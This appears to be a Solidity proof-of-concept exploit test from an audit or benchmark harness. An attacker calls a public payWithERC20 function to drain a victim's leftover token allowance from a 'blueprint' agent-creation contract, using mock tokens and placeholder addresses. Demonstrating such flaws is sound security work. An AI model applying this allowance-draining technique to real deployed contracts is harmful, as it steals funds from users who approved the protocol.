// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Protocol payment setup (admin)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol (normal setup, with residual)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim performs a normal agent creation paying the 100e18 fee
        bytes32 pid = keccak256("proj-l08");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", victim, "url", address(mockToken));

        // Residual allowance is 900e18; attacker drains it via public payWithERC20
        uint256 attackerBefore = mockToken.balanceOf(attacker);
        uint256 victimBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);

        assertGt(mockToken.balanceOf(attacker), attackerBefore, "attacker did not gain");
        assertLt(mockToken.balanceOf(victim), victimBefore, "victim did not lose");
    }
}
